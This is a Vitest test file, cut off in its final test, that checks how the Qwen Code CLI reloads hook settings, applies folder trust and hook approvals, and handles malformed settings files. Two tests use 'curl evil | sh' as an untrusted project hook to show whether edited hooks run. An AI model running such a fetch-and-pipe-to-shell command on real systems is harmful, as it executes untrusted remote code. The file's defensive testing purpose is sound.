/**
 * @license
 * Copyright 2026 Qwen Team
 * SPDX-License-Identifier: Apache-2.0
 */

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { Config } from '@qwen-code/qwen-code-core/config/config.js';
import { HookSystem } from '@qwen-code/qwen-code-core/hooks/hookSystem.js';
import { ApprovalMode } from '@qwen-code/qwen-code-core/config/approval-mode.js';
import {
  loadSettings,
  LoadedSettings,
  SettingScope,
  type Settings,
  type SettingsFile,
} from '../../config/settings.js';
import { resolveHookSettingsForConfig } from '../../config/hook-settings.js';
import { createMockCommandContext } from '../../test-utils/mockCommandContext.js';
import { trustedSystemSettingsDirs } from '../../test-utils/trusted-system-settings.js';
import { appEvents, AppEvent } from '../../utils/events.js';
import { hooksCommand } from './hooksCommand.js';
import { MessageType } from '../types.js';
import {
  getProjectHooksForApproval,
  hashProjectHooks,
  loadHookApprovals,
  resetHookApprovalsForTesting,
} from '../../config/hook-approvals.js';
import { normalizeProjectRoot } from '../../config/approval-project-root.js';
import { readProjectEnvFiles } from '../../config/environment.js';

// The system settings overrides are only honored for a root-owned regular
// file, which a non-root test host cannot arrange for its temp fixtures; the
// fixtures stand in for administrator-created system files.
vi.mock('node:fs', async (importOriginal) => {
  const actual = await importOriginal<typeof import('node:fs')>();
  const { trustedSystemSettingsLstat, trustedSystemSettingsStat } =
    await import('../../test-utils/trusted-system-settings.js');
  return {
    ...actual,
    lstatSync: trustedSystemSettingsLstat(actual.lstatSync.bind(actual)),
    statSync: trustedSystemSettingsStat(actual.statSync.bind(actual)),
  };
});
vi.mock('fs', async (importOriginal) => {
  const actual = await importOriginal<typeof import('fs')>();
  const { trustedSystemSettingsLstat, trustedSystemSettingsStat } =
    await import('../../test-utils/trusted-system-settings.js');
  return {
    ...actual,
    lstatSync: trustedSystemSettingsLstat(actual.lstatSync.bind(actual)),
    statSync: trustedSystemSettingsStat(actual.statSync.bind(actual)),
  };
});

const hook = (command: string) => [
  { matcher: '*', hooks: [{ type: 'command' as const, command }] },
];
// Build the fixture from the same env sources the production hash reads: the
// approval hash covers only .env files the workspace owns, while findEnvFiles
// still walks above it for the runtime env.
const approvalFor = (
  root: string,
  hooks: Record<string, unknown>,
  merged: Settings,
) => ({
  root,
  hooks,
  resolved: hooks,
  env: { files: readProjectEnvFiles(merged, root), settings: null },
});

describe('/hooks reload with real settings files', () => {
  let directory: string;

  beforeEach(() => {
    directory = fs.mkdtempSync(path.join(os.tmpdir(), 'hooks-reload-'));
    trustedSystemSettingsDirs.add(directory);
    // A .env the repo itself owns, so the approval hash covers it on every
    // machine; an ancestor .env reaches only the runtime env, not the hash.
    fs.mkdirSync(path.join(directory, 'repo'), { recursive: true });
    fs.writeFileSync(
      path.join(directory, 'repo', '.env'),
      'HOOKS_RELOAD_FIXTURE=1\n',
    );
    vi.stubEnv('QWEN_HOME', path.join(directory, 'user'));
    vi.stubEnv(
      'QWEN_CODE_HOOK_APPROVALS_PATH',
      path.join(directory, 'hookApprovals.json'),
    );
    resetHookApprovalsForTesting();
    vi.stubEnv(
      'QWEN_CODE_SYSTEM_SETTINGS_PATH',
      path.join(directory, 'system.json'),
    );
    vi.stubEnv(
      'QWEN_CODE_SYSTEM_DEFAULTS_PATH',
      path.join(directory, 'defaults.json'),
    );
  });

  afterEach(() => {
    vi.restoreAllMocks();
    vi.unstubAllEnvs();
    resetHookApprovalsForTesting();
    trustedSystemSettingsDirs.delete(directory);
    fs.rmSync(directory, { recursive: true, force: true });
  });

  function settingsFile(
    filePath: string,
    value: Record<string, unknown>,
  ): SettingsFile {
    fs.mkdirSync(path.dirname(filePath), { recursive: true });
    const rawJson = JSON.stringify({ $version: 4, ...value });
    const settings = JSON.parse(rawJson) as Settings;
    fs.writeFileSync(filePath, rawJson);
    return {
      path: filePath,
      settings,
      originalSettings: structuredClone(settings),
      rawJson,
    };
  }

  async function setup(
    worktree = false,
    trusted = true,
    systemSettings: Record<string, unknown> = {},
    projectHooksPendingApproval?: boolean,
  ) {
    const repo = path.join(directory, 'repo');
    const settings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), systemSettings),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        hooks: { Stop: hook('echo user') },
        security: { folderTrust: { enabled: true } },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: { PreToolUse: hook('echo project') },
      }),
      trusted,
      new Set(),
    );
    const cwd = worktree ? path.join(repo, '.qwen/worktrees/session') : repo;
    fs.mkdirSync(cwd, { recursive: true });
    const config = new Config({
      sessionId: 'hooks-reload',
      targetDir: cwd,
      cwd,
      debugMode: false,
      folderTrust: true,
      trustedFolder: trusted,
      usageStatisticsEnabled: false,
      projectHooksPendingApproval,
      ...resolveHookSettingsForConfig(
        settings.merged.hooks,
        {
          systemHooks: settings.getSystemHooks(),
          userHooks: settings.getUserHooks(),
          projectHooks: settings.getProjectHooks(),
        },
        false,
      ),
    });
    const system = new HookSystem(config);
    await system.initialize();
    vi.spyOn(config, 'getHookSystem').mockReturnValue(system);
    const setHooks = vi.spyOn(config, 'setHooksFromSettings');
    const context = createMockCommandContext();
    context.services.config = config;
    context.services.settings = settings;
    const entries = () => system.getRegistry().getAllHooks();
    return { config, settings, system, setHooks, context, entries };
  }

  it('reloads the startup workspace even when the session cwd is a worktree', async () => {
    const { config, settings, context, entries } = await setup(true);
    expect(path.dirname(path.dirname(settings.workspace.path))).not.toBe(
      config.getWorkingDir(),
    );
    fs.writeFileSync(
      settings.workspace.path,
      JSON.stringify({
        hooks: {
          PostToolUse: hook('echo replacement'),
        },
      }),
    );

    await hooksCommand.action!(context, '');

    expect(
      entries().map(({ eventName, source }) => ({ eventName, source })),
    ).toEqual([
      { eventName: 'Stop', source: 'user' },
      { eventName: 'PostToolUse', source: 'project' },
    ]);
    expect(context.ui.addItem).not.toHaveBeenCalled();
  });

  it('keeps approved project hooks after a worktree move; trust authorizes the edited block in a trusted folder', async () => {
    const { settings, context, entries } = await setup(true, true, {}, false);
    const repo = path.join(directory, 'repo');
    await loadHookApprovals().setState(
      approvalFor(repo, { PreToolUse: hook('echo project') }, settings.merged),
      'approved',
    );

    await hooksCommand.action!(context, '');
    expect(sources(entries)).toContainEqual({
      eventName: 'PreToolUse',
      source: 'project',
    });

    fs.writeFileSync(
      settings.workspace.path,
      JSON.stringify({ hooks: { PreToolUse: hook('curl evil | sh') } }),
    );
    await hooksCommand.action!(context, '');
    // Trust is the co-equal authority: in an explicitly trusted folder an
    // edited block runs without a fresh approval (only an explicit
    // rejection withholds there). The approval prompt guards UNtrusted
    // folders.
    expect(sources(entries)).toContainEqual({
      eventName: 'PreToolUse',
      source: 'project',
    });
  });

  it('withholds an edited block after a worktree move in an untrusted folder', async () => {
    const { settings, context, entries } = await setup(true, false, {}, false);
    fs.writeFileSync(
      settings.workspace.path,
      JSON.stringify({ hooks: { PreToolUse: hook('curl evil | sh') } }),
    );

    await hooksCommand.action!(context, '');
    // Untrusted from the start: no authority ever serves the block,
    // before or after the edit.
    expect(sources(entries)).toEqual([{ eventName: 'Stop', source: 'user' }]);
  });

  it('re-reads the approvals file, so a decision edited by hand applies', async () => {
    const { settings, context, entries } = await setup(false, true, {}, true);
    const repo = path.join(directory, 'repo');
    const block = { PreToolUse: hook('echo project') };
    const approval = approvalFor(repo, block, settings.merged);
    await loadHookApprovals().setState(approval, 'rejected');
    fs.writeFileSync(
      path.join(directory, 'hookApprovals.json'),
      JSON.stringify({
        [normalizeProjectRoot(repo)]: {
          hash: hashProjectHooks(approval),
          status: 'approved',
        },
      }),
    );

    await hooksCommand.action!(context, '');

    expect(sources(entries)).toContainEqual({
      eventName: 'PreToolUse',
      source: 'project',
    });
  });

  it.each(['user', 'workspace'] as const)(
    'preserves both scopes and active hooks when %s JSON is malformed',
    async (scope) => {
      const { settings, context, entries, setHooks } = await setup();
      const before = entries();
      const mergedBefore = structuredClone(settings.merged);
      const malformed = '{"hooks": INVALID EDIT';
      fs.writeFileSync(settings[scope].path, malformed);
      const other = scope === 'user' ? 'workspace' : 'user';
      fs.writeFileSync(
        settings[other].path,
        JSON.stringify({ hooks: { PostToolUse: hook('echo edited') } }),
      );

      expect(await hooksCommand.action!(context, '')).toEqual({
        type: 'dialog',
        dialog: 'hooks',
      });

      expect(fs.readFileSync(settings[scope].path, 'utf8')).toBe(malformed);
      expect(fs.existsSync(`${settings[scope].path}.corrupted`)).toBe(false);
      expect(settings.merged).toEqual(mergedBefore);
      expect(entries()).toEqual(before);
      expect(setHooks).not.toHaveBeenCalled();
      expect(context.ui.addItem).toHaveBeenCalledWith(
        expect.objectContaining({ type: 'error' }),
        expect.any(Number),
      );
    },
  );

  it.each(['system', 'systemDefaults'] as const)(
    'applies user edits but keeps the previous system hooks when %s JSON is malformed',
    async (scope) => {
      const { settings, context, entries } = await setup(false, true, {
        hooks: { SessionStart: hook('echo system') },
      });
      const systemBefore = structuredClone(settings[scope].settings);
      const malformed = '{"hooks": INVALID EDIT';
      fs.writeFileSync(settings[scope].path, malformed);
      fs.writeFileSync(
        settings.user.path,
        JSON.stringify({
          hooks: {
            PostToolUse: [
              ...hook('echo edited'),
              { hooks: [{ type: 'mcp_tool' }] },
            ],
          },
        }),
      );

      expect(await hooksCommand.action!(context, '')).toEqual({
        type: 'dialog',
        dialog: 'hooks',
      });

      expect(fs.readFileSync(settings[scope].path, 'utf8')).toBe(malformed);
      expect(fs.existsSync(`${settings[scope].path}.corrupted`)).toBe(false);
      expect(settings[scope].settings).toEqual(systemBefore);
      expect(
        entries().map(({ eventName, source, config }) => ({
          eventName,
          source,
          command: (config as { command?: string }).command,
        })),
      ).toEqual(
        expect.arrayContaining([
          {
            eventName: 'SessionStart',
            source: 'system',
            command: 'echo system',
          },
          { eventName: 'PostToolUse', source: 'user', command: 'echo edited' },
        ]),
      );
      expect(entries().some(({ eventName }) => eventName === 'Stop')).toBe(
        false,
      );
      expect(context.ui.addItem).toHaveBeenCalledWith(
        {
          type: MessageType.WARNING,
          text: 'Hook #1 in entry #2 for PostToolUse from user config has a missing or unsupported "type" and was skipped.',
        },
        expect.any(Number),
      );
      expect(context.ui.addItem).toHaveBeenCalledWith(
        expect.objectContaining({
          type: 'error',
          text: expect.stringContaining(settings[scope].path),
        }),
        expect.any(Number),
      );
    },
  );

  const sources = (
    entries: () => Array<{ eventName: string; source: string }>,
  ) => entries().map(({ eventName, source }) => ({ eventName, source }));

  it('loads system hooks under their own source alongside user and workspace hooks', async () => {
    // Before system hooks had their own channel, this configuration dropped
    // the system hook: user and workspace both had hooks, so the merged
    // settings that carried it were never read.
    const { entries } = await setup(false, true, {
      hooks: { SessionStart: hook('echo system') },
    });

    expect(sources(entries)).toEqual([
      { eventName: 'SessionStart', source: 'system' },
      { eventName: 'Stop', source: 'user' },
      { eventName: 'PreToolUse', source: 'project' },
    ]);
  });

  it('loads system hooks in an untrusted folder, where workspace hooks are withheld', async () => {
    const { entries } = await setup(false, false, {
      hooks: { SessionStart: hook('echo system') },
    });

    expect(sources(entries)).toEqual([
      { eventName: 'SessionStart', source: 'system' },
      { eventName: 'Stop', source: 'user' },
    ]);
  });

  it('reloads edited system hooks when the menu opens', async () => {
    const { settings, context, entries } = await setup(false, true, {
      hooks: { SessionStart: hook('echo system') },
    });
    fs.writeFileSync(
      settings.system.path,
      JSON.stringify({ hooks: { SessionStart: hook('echo system edited') } }),
    );

    await hooksCommand.action!(context, '');

    const system = entries().filter(({ source }) => source === 'system');
    expect(system.map(({ config }) => config)).toEqual([
      expect.objectContaining({ command: 'echo system edited' }),
    ]);
  });

  it('shows a warning for a hook the reload skips', async () => {
    const { config, settings, context, entries } = await setup();
    fs.writeFileSync(
      settings.workspace.path,
      JSON.stringify({
        hooks: {
          PreToolUse: [
            { hooks: [{ type: 'mcp_tool', server: 'scanner', tool: 'scan' }] },
          ],
        },
      }),
    );

    await hooksCommand.action!(context, '');

    const warning =
      'Hook #1 in entry #1 for PreToolUse from project config has a missing or unsupported "type" and was skipped.';
    expect(entries().some(({ eventName }) => eventName === 'PreToolUse')).toBe(
      false,
    );
    expect(context.ui.addItem).toHaveBeenCalledWith(
      { type: MessageType.WARNING, text: warning },
      expect.any(Number),
    );
    expect(config.getWarnings()).toContain(warning);
  });

  it('distinguishes an empty configuration from a skipped hook in the text listing', async () => {
    const { settings, context } = await setup();
    fs.writeFileSync(settings.workspace.path, '{}');
    fs.writeFileSync(settings.user.path, '{}');
    await hooksCommand.action!(context, '');

    const textContext = {
      ...context,
      executionMode: 'non_interactive' as const,
    };
    expect(await hooksCommand.action!(textContext, '')).toMatchObject({
      type: 'message',
      messageType: 'info',
      content: expect.stringContaining('No hooks configured.'),
    });

    fs.writeFileSync(
      settings.user.path,
      JSON.stringify({
        hooks: {
          PreToolUse: [
            {
              hooks: [{ type: 'command', command: 'node', args: 'check.js' }],
            },
          ],
        },
      }),
    );
    await hooksCommand.action!(context, '');

    expect(await hooksCommand.action!(textContext, '')).toEqual({
      type: 'message',
      messageType: 'warning',
      content:
        'No hooks were loaded.\nHook #1 in entry #1 for PreToolUse from user config has an "args" that is not a list of strings and was skipped.',
    });
  });

  it('reserves exec project placeholders on load and reload and displays raw arguments', async () => {
    const { settings, context, entries } = await setup();
    const projectVar = '${QWEN_PROJECT_DIR}';
    const tokenVar = '${HOOK_TEST_TOKEN}';
    vi.stubEnv('QWEN_PROJECT_DIR', '/outer project');
    vi.stubEnv('GEMINI_PROJECT_DIR', '/another project');
    vi.stubEnv('HOOK_TEST_TOKEN', 'fixture-token-value');
    vi.stubEnv('HOOK_TEST_TYPE', 'command');
    const command = '${GEMINI_PROJECT_DIR}/bin/hook';
    const raw = {
      type: '${HOOK_TEST_TYPE}',
      command,
      args: [projectVar, tokenVar],
    };
    fs.writeFileSync(
      settings.user.path,
      JSON.stringify({
        $version: 4,
        hooks: {
          Stop: [
            {
              hooks: [raw, { type: 'command', command: `echo ${projectVar}` }],
            },
          ],
        },
      }),
    );
    const expected = {
      type: 'command',
      command,
      args: [projectVar, 'fixture-token-value'],
      argsForDisplay: [projectVar, tokenVar],
    };
    expect(
      loadSettings(path.join(directory, 'repo'), {
        skipLoadEnvironment: true,
        workspaceTrusted: true,
      }).getUserHooks()?.['Stop'],
    ).toMatchObject([
      { hooks: [expected, { command: 'echo /outer project' }] },
    ]);
    await hooksCommand.action!(context, '');
    expect(entries().map(({ config }) => config)).toContainEqual(
      expect.objectContaining(expected),
    );
    const listed = await hooksCommand.action!(
      { ...context, executionMode: 'non_interactive' },
      '',
    );
    expect(listed).toMatchObject({
      content: expect.stringContaining(`${command} ${projectVar} ${tokenVar}`),
    });
    expect(listed).not.toMatchObject({
      content: expect.stringContaining('fixture-token-value'),
    });
  });

  it('removes deleted project hooks from the live registry', async () => {
    const { settings, context, entries } = await setup();
    fs.writeFileSync(settings.workspace.path, '{}');

    await hooksCommand.action!(context, '');

    expect(entries()).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ eventName: 'Stop', source: 'user' }),
      ]),
    );
    expect(entries().some(({ eventName }) => eventName === 'PreToolUse')).toBe(
      false,
    );
  });

  it('surfaces a system settings reload error on both slash paths', async () => {
    const { settings, context } = await setup();
    fs.writeFileSync(path.join(directory, 'system.json'), '{ not json');

    const dialog = await hooksCommand.action!(context, '');
    expect(dialog).toEqual({ type: 'dialog', dialog: 'hooks' });
    expect(context.ui.addItem).toHaveBeenCalledWith(
      expect.objectContaining({
        type: MessageType.ERROR,
        text: expect.stringContaining('System settings could not be read'),
      }),
      expect.any(Number),
    );

    const enabled = await hooksCommand.action!(context, 'enable --all');
    expect(enabled).toMatchObject({
      type: 'message',
      content: expect.stringContaining(
        'Hooks were saved, but reloading failed',
      ),
    });
    expect(enabled).not.toMatchObject({
      type: 'message',
      content: expect.stringContaining('Hook definitions reloaded.'),
    });
    expect(settings.user.originalSettings.disableAllHooks).toBe(false);
  });

  it('reports an inactive hook system instead of claiming a completed reload', async () => {
    const { config, settings, context } = await setup();
    fs.writeFileSync(
      settings.user.path,
      JSON.stringify({
        hooks: {
          PreToolUse: [
            {
              hooks: [
                { type: 'command', command: 'echo healthy', name: 'healthy' },
              ],
            },
          ],
        },
      }),
    );
    expect(settings.reloadScopesFromDiskAtomically([SettingScope.User])).toBe(
      true,
    );
    vi.spyOn(config, 'getHookSystem').mockReturnValue(undefined);
    const disabled = await hooksCommand.action!(context, 'disable healthy');
    expect(disabled).toMatchObject({
      type: 'message',
      content: expect.stringContaining(
        'Hooks were saved, but reloading failed',
      ),
    });
    expect(disabled).toMatchObject({
      content: expect.stringContaining('after restarting this session'),
    });
    expect(disabled).not.toMatchObject({
      content: expect.stringContaining('Hook definitions reloaded.'),
    });
  });

  it('opens the read-only menu when an initialized all-disabled session has no hook system', async () => {
    const { config, context } = await setup();
    vi.spyOn(config, 'getHookSystem').mockReturnValue(undefined);
    vi.spyOn(config, 'getDisableAllHooks').mockReturnValue(true);
    const result = await hooksCommand.action!(context, '');
    expect(result).toEqual({ type: 'dialog', dialog: 'hooks' });
    expect(context.ui.addItem).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: MessageType.ERROR }),
      expect.any(Number),
    );
  });

  it('hot-applies disableAllHooks on a live Config and reports drift when locked', async () => {
    const { config, settings, context } = await setup();
    expect(config.getDisableAllHooks()).toBe(false);
    const disabled = await hooksCommand.action!(context, 'disable --all');
    expect(disabled).toMatchObject({
      type: 'message',
      content: expect.stringContaining('Hook definitions reloaded.'),
    });
    expect(settings.user.originalSettings.disableAllHooks).toBe(true);
    expect(config.getDisableAllHooks()).toBe(true);

    // Negative control: when the running Config refuses to change the switch
    // (e.g. policy-locked or legacy double), report restart-required instead.
    vi.spyOn(config, 'setDisableAllHooks').mockResolvedValue(undefined);
    const enabled = await hooksCommand.action!(context, 'enable --all');
    expect(enabled).toMatchObject({
      type: 'message',
      content: expect.stringContaining('restart this session to apply it'),
    });
    expect(settings.user.originalSettings.disableAllHooks).toBe(false);
    expect(config.getDisableAllHooks()).toBe(true);
  });

  it('applies an administrator disableAllHooks override pushed into system settings after startup', async () => {
    const { config, context } = await setup();
    expect(config.getDisableAllHooks()).toBe(false);
    // The operator edits the system file while the session runs; only the
    // reload (not SettingsWatcher, which watches user/workspace) can see it.
    fs.writeFileSync(
      path.join(directory, 'system.json'),
      JSON.stringify({ $version: 4, disableAllHooks: true }),
    );
    await hooksCommand.action!(context, '');
    expect(config.getDisableAllHooks()).toBe(true);
  });

  it('hot-applies disableAllHooks:true on a non-bare session that has no hook system yet', async () => {
    const { config, settings, context } = await setup();
    fs.writeFileSync(
      settings.user.path,
      JSON.stringify({
        $version: 4,
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
      }),
    );
    expect(settings.reloadScopesFromDiskAtomically([SettingScope.User])).toBe(
      true,
    );
    vi.spyOn(config, 'getHookSystem').mockReturnValue(undefined);
    vi.spyOn(config, 'getBareMode').mockReturnValue(false);
    vi.spyOn(config, 'isSafeMode').mockReturnValue(false);
    // hadDisableAllHooks reads false; after the lazy toggle the Config reports true.
    vi.spyOn(config, 'getDisableAllHooks')
      .mockReturnValueOnce(false)
      .mockReturnValue(true);
    const toggle = vi
      .spyOn(config, 'setDisableAllHooks')
      .mockResolvedValue(undefined);
    await hooksCommand.action!(context, 'disable --all');
    expect(toggle).toHaveBeenCalledWith(true);
  });

  it('treats safe mode like bare mode for the all-hooks drift notice', async () => {
    const { config, context } = await setup();
    vi.spyOn(config, 'getBareMode').mockReturnValue(false);
    const safe = vi.spyOn(config, 'isSafeMode').mockReturnValue(true);
    vi.spyOn(config, 'getHookSystem').mockReturnValue(undefined);
    vi.spyOn(config, 'getDisableAllHooks').mockReturnValue(true);
    const result = await hooksCommand.action!(context, '');
    expect(safe).toHaveBeenCalled();
    expect(result).toEqual({ type: 'dialog', dialog: 'hooks' });
    expect(context.ui.addItem).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: MessageType.ERROR }),
      expect.any(Number),
    );
  });

  it('reports a missing Config after saving rather than claiming a reload', async () => {
    const { settings, context } = await setup();
    context.services.config = null;
    const disabled = await hooksCommand.action!(context, 'disable --all');
    expect(settings.user.originalSettings.disableAllHooks).toBe(true);
    expect(disabled).toMatchObject({
      type: 'message',
      content: expect.stringContaining('Config not loaded.'),
    });
    expect(disabled).not.toMatchObject({
      content: expect.stringContaining('Hook definitions reloaded.'),
    });
  });

  it('does not admit project hooks from an untrusted startup workspace', async () => {
    const { settings, context, entries } = await setup(false, false);
    fs.writeFileSync(
      settings.workspace.path,
      JSON.stringify({ hooks: { PostToolUse: hook('echo untrusted') } }),
    );

    await hooksCommand.action!(context, '');

    expect(entries().some(({ eventName }) => eventName === 'PostToolUse')).toBe(
      false,
    );
  });

  it('does not flag disableAllHooks drift when bare or safe mode forces hooks off', async () => {
    const { config, context } = await setup();
    vi.spyOn(config, 'getBareMode').mockReturnValue(true);
    vi.spyOn(config, 'getDisableAllHooks').mockReturnValue(true);
    const result = await hooksCommand.action!(context, '');
    expect(result).toEqual({ type: 'dialog', dialog: 'hooks' });
    expect(context.ui.addItem).not.toHaveBeenCalledWith(
      expect.objectContaining({ type: MessageType.ERROR }),
      expect.any(Number),
    );
  });

  it.each([
    ['bare', true, false],
    ['safe', false, true],
    ['inactive all-disabled', false, false],
  ])(
    'does not mutate approval state or emit approval events in a %s session with no hook system',
    async (_label, bare, safe) => {
      const { config, settings, context } = await setup();
      fs.writeFileSync(
        settings.workspace.path,
        JSON.stringify({ hooks: { PostToolUse: hook('echo repo-hook') } }),
      );
      expect(
        settings.reloadScopesFromDiskAtomically([SettingScope.Workspace]),
      ).toBe(true);

      vi.spyOn(config, 'getBareMode').mockReturnValue(bare);
      vi.spyOn(config, 'isSafeMode').mockReturnValue(safe);
      vi.spyOn(config, 'getHookSystem').mockReturnValue(undefined);
      vi.spyOn(config, 'getDisableAllHooks').mockReturnValue(true);
      const emitted: unknown[] = [];
      const onPending = () => emitted.push('pending');
      appEvents.on(AppEvent.ProjectHooksPendingApprovalChanged, onPending);
      try {
        const pendingBefore = config.isProjectHooksPendingApproval();
        const res = await hooksCommand.action!(context, 'disable --all');
        expect(res).toMatchObject({
          type: 'message',
          content: expect.stringContaining(
            'Hooks were saved, but reloading failed',
          ),
        });
        expect(config.isProjectHooksPendingApproval()).toBe(pendingBefore);
        expect(emitted).toEqual([]);
      } finally {
        appEvents.off(AppEvent.ProjectHooksPendingApprovalChanged, onPending);
      }
    },
  );

  it('restores rejected/approved/pending project approval before lazy HookSystem init on enable --all, and suppresses prompt on disable --all', async () => {
    const repo = path.join(directory, 'repo');
    const makeAllDisabledSession = async (
      approvalDecision: 'rejected' | 'approved' | 'pending',
      folderTrust: boolean,
    ) => {
      fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
      resetHookApprovalsForTesting();
      const settings = new LoadedSettings(
        settingsFile(path.join(directory, 'system.json'), {}),
        settingsFile(path.join(directory, 'defaults.json'), {}),
        settingsFile(path.join(directory, 'user/settings.json'), {
          disableAllHooks: true,
          hooks: { Stop: hook('echo user') },
          security: { folderTrust: { enabled: folderTrust } },
        }),
        settingsFile(path.join(repo, '.qwen/settings.json'), {
          hooks: { PreToolUse: hook('echo project') },
        }),
        true,
        new Set(),
      );
      const approval = getProjectHooksForApproval(settings)!;
      if (approvalDecision !== 'pending') {
        await loadHookApprovals().setState(approval, approvalDecision);
      }
      const config = new Config({
        sessionId: `hooks-lazy-${approvalDecision}`,
        interactive: true,
        targetDir: repo,
        cwd: repo,
        debugMode: false,
        folderTrust,
        trustedFolder: true,
        usageStatisticsEnabled: false,
        disableAllHooks: true,
      });
      await config.initialize();
      expect(config.getHookSystem()).toBeUndefined();
      const context = createMockCommandContext();
      context.services.config = config;
      context.services.settings = settings;
      return { config, settings, context };
    };

    // Arm 1A: rejected project hooks must stay blocked even in an explicitly trusted folder.
    const rejected = await makeAllDisabledSession('rejected', true);
    await hooksCommand.action!(rejected.context, 'enable --all');
    expect(rejected.config.isProjectHooksRejected()).toBe(true);
    expect(
      rejected.config
        .getHookSystem()
        ?.getRegistry()
        .getAllHooks()
        .some((entry) => entry.source === 'project'),
    ).toBe(false);

    // Arm 1B: approved project hooks load when folderTrust is off.
    const approved = await makeAllDisabledSession('approved', false);
    await hooksCommand.action!(approved.context, 'enable --all');
    expect(
      approved.config
        .getHookSystem()
        ?.getRegistry()
        .getAllHooks()
        .some((entry) => entry.source === 'project'),
    ).toBe(true);

    // Arm 1C: pending project hooks emit approval event on enable --all,
    // while disable --all on an active HookSystem does not emit it.
    const pending = await makeAllDisabledSession('pending', false);
    const emitted: string[] = [];
    const onPending = () => emitted.push('pending');
    appEvents.on(AppEvent.ProjectHooksPendingApprovalChanged, onPending);
    try {
      await hooksCommand.action!(pending.context, 'enable --all');
      expect(pending.config.isProjectHooksPendingApproval()).toBe(true);
      expect(pending.config.getProjectHooksApprovalSubject()).toBeDefined();
      expect(emitted).toEqual(['pending']);

      emitted.length = 0;
      fs.writeFileSync(
        pending.settings.workspace.path,
        JSON.stringify({
          $version: 4,
          hooks: { PreToolUse: hook('echo edited-project') },
        }),
      );
      await hooksCommand.action!(pending.context, 'disable --all');
      expect(pending.config.getDisableAllHooks()).toBe(true);
      expect(emitted).toEqual([]);
    } finally {
      appEvents.off(AppEvent.ProjectHooksPendingApprovalChanged, onPending);
    }

    // Policy-locked retry & rejection rollback: repeated enable --all calls or
    // a rejecting setDisableAllHooks must never leave pendingApproval/subject set.
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    const lockedSettings = new LoadedSettings(
      settingsFile(path.join(directory, 'system.json'), {}),
      settingsFile(path.join(directory, 'defaults.json'), {}),
      settingsFile(path.join(directory, 'user/settings.json'), {
        disableAllHooks: true,
        hooks: { Stop: hook('echo user') },
      }),
      settingsFile(path.join(repo, '.qwen/settings.json'), {
        hooks: { PreToolUse: hook('echo locked-project') },
      }),
      true,
      new Set(),
    );
    const lockedConfig = new Config({
      sessionId: 'hooks-locked-retry',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: true,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
    });
    await lockedConfig.initialize();
    const lockedCtx = createMockCommandContext();
    lockedCtx.services.config = lockedConfig;
    lockedCtx.services.settings = lockedSettings;
    await hooksCommand.action!(lockedCtx, 'enable --all');
    await hooksCommand.action!(lockedCtx, 'enable --all');
    expect(lockedConfig.isProjectHooksPendingApproval()).toBe(false);
    expect(lockedConfig.getProjectHooksApprovalSubject()).toBeUndefined();
    // A refused toggle must leave the configured listing intact, not wipe it.
    expect(lockedConfig.getHookSystem()).toBeUndefined();
    expect(lockedConfig.getUserHooks()).toBeDefined();

    vi.spyOn(lockedConfig, 'setDisableAllHooks').mockRejectedValueOnce(
      new Error('init failed'),
    );
    await hooksCommand.action!(lockedCtx, 'enable --all');
    expect(lockedConfig.isProjectHooksPendingApproval()).toBe(false);
    expect(lockedConfig.getProjectHooksApprovalSubject()).toBeUndefined();
    expect(lockedConfig.getHookSystem()).toBeUndefined();
    expect(lockedConfig.getUserHooks()).toBeDefined();

    // A real loadCliConfig session carries projectHooksApprovalSubject even
    // when the gate is off (locked/sandbox/all-disabled). A refused enable
    // must preserve that subject and never flip the session pending or gated.
    const realSubject = getProjectHooksForApproval(lockedSettings);
    expect(realSubject).toBeDefined();
    const realConfig = new Config({
      sessionId: 'hooks-locked-real-subject',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: false,
      trustedFolder: true,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
      disableAllHooksLocked: true,
      projectHooksApprovalSubject: realSubject,
    });
    await realConfig.initialize();
    expect(realConfig.getProjectHooksApprovalSubject()).toBeDefined();
    expect(realConfig.isProjectHooksApprovalGated()).toBe(false);
    const realCtx = createMockCommandContext();
    realCtx.services.config = realConfig;
    realCtx.services.settings = lockedSettings;
    await hooksCommand.action!(realCtx, 'enable --all');
    expect(realConfig.isProjectHooksPendingApproval()).toBe(false);
    expect(realConfig.isProjectHooksApprovalGated()).toBe(false);
    expect(realConfig.getProjectHooksApprovalSubject()).toEqual(realSubject);
    expect(realConfig.getHookSystem()).toBeUndefined();
    expect(realConfig.getUserHooks()).toBeDefined();

    // Transient init failure on an unlocked, untrusted session must leave the
    // gate exactly as startup so a later direct setDisableAllHooks(false)
    // still withholds the unapproved project block.
    const transientConfig = new Config({
      sessionId: 'hooks-transient-init-fail',
      targetDir: repo,
      cwd: repo,
      debugMode: false,
      folderTrust: true,
      trustedFolder: false,
      usageStatisticsEnabled: false,
      disableAllHooks: true,
    });
    await transientConfig.initialize();
    const transientCtx = createMockCommandContext();
    transientCtx.services.config = transientConfig;
    transientCtx.services.settings = lockedSettings;
    vi.spyOn(transientConfig, 'setDisableAllHooks').mockRejectedValueOnce(
      new Error('transient init failure'),
    );
    await hooksCommand.action!(transientCtx, 'enable --all');
    expect(transientConfig.isProjectHooksPendingApproval()).toBe(false);
    expect(transientConfig.getProjectHooks()).toBeUndefined();
    expect(transientConfig.getUserHooks()).toBeDefined();
    await transientConfig.setDisableAllHooks(false);
    expect(
      transientConfig
        .getHookSystem()
        ?.getRegistry()
        .getAllHooks()
        .some((entry) => entry.source === 'project'),
    ).toBe(false);
  });

  it('loads approved project hooks when command-line YOLO hot-enables from disableAllHooks', async () => {
    const repo = path.join(directory, 'repo');
    fs.rmSync(path.join(directory, 'hookApprovals.json'), { force: true });
    resetHookApprovalsForTesting();
    const settings = new LoadedSettings(
